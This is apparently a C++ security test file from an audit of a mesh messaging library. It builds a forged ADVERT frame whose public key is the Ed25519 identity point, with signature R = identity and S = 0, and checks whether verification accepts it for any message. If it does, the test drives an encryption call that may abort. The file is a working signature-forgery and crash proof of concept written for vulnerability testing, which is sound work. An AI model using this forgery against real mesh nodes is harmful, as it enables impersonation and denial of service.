// SPDX-License-Identifier: BSD-3-Clause
// R02: does verify_advert accept a forged ADVERT whose pubkey is a
// small-order point (identity: y=1, encoded 01 00..00)?  With A = identity,
// the Ed25519 equation [S]B = R + [k]A reduces to [S]B = R, so
// R = identity, S = 0 is a valid signature over ANY message under a
// non-cofactor-checking verifier.  If accepted, the attacker's "contact"
// carries a pubkey that later aborts in x25519_ecdh_from_ed25519 (R01).
#define MESHY_MESHCORE_IMPLEMENTATION
#include <meshy/meshcore/meshcore.h>
#include <cstdio>
#include <cstring>

using namespace meshy::meshcore;

int main() {
    // Build ADVERT payload: pubkey(32) | ts(4) | sig(64) | app_data
    std::uint8_t payload[100 + 6] = {};
    payload[0] = 0x01;                                // pubkey = identity point
    store_le_u32(payload + 32, 1900000000u);          // timestamp
    payload[36] = 0x01;                               // R = identity; S = 0
    const char name[] = "Evil";
    payload[100] = 0x81;                              // type=Chat, has_name
    std::memcpy(payload + 101, name, 4);

    std::uint8_t frame[2 + sizeof payload];
    frame[0] = pack_header(1, 0x04);
    frame[1] = 0;
    std::memcpy(frame + 2, payload, sizeof payload);

    Frame f;
    std::printf("decode_frame: %s\n", to_string(decode_frame({frame, sizeof frame}, f)));
    Advert a;
    std::printf("decode_advert: %s\n", to_string(decode_advert(f.payload, a)));
    std::printf("is_valid_pubkey: %d\n", is_valid_pubkey(a.pubkey));
    const bool ok = verify_advert(a);
    std::printf("verify_advert (identity pubkey, R=identity, S=0): %s\n", ok ? "ACCEPTED" : "rejected");

    // Also: any message, i.e. this "signature" is universal.
    store_le_u32(payload + 32, 1900000001u);
    decode_advert({payload, sizeof payload}, a);
    std::printf("verify_advert with different timestamp: %s\n", verify_advert(a) ? "ACCEPTED" : "rejected");

    if (ok) {
        // Now a local node sends this contact a TXT_MSG, or receives a
        // PAIR-ENC frame with src_hash 0x01 and tries this contact.
        std::uint8_t alice_seed[32]; std::memset(alice_seed, 0xAA, 32);
        std::uint8_t wire[64];
        const std::uint8_t msg[] = "hi";
        std::printf("pair_enc_encrypt to accepted contact...\n"); std::fflush(stdout);
        pair_enc_encrypt(alice_seed, a.pubkey, a.pubkey[0], 0xe7,
                         {msg, sizeof msg}, {wire, sizeof wire});
        std::printf("survived\n");
    }
    return 0;
}
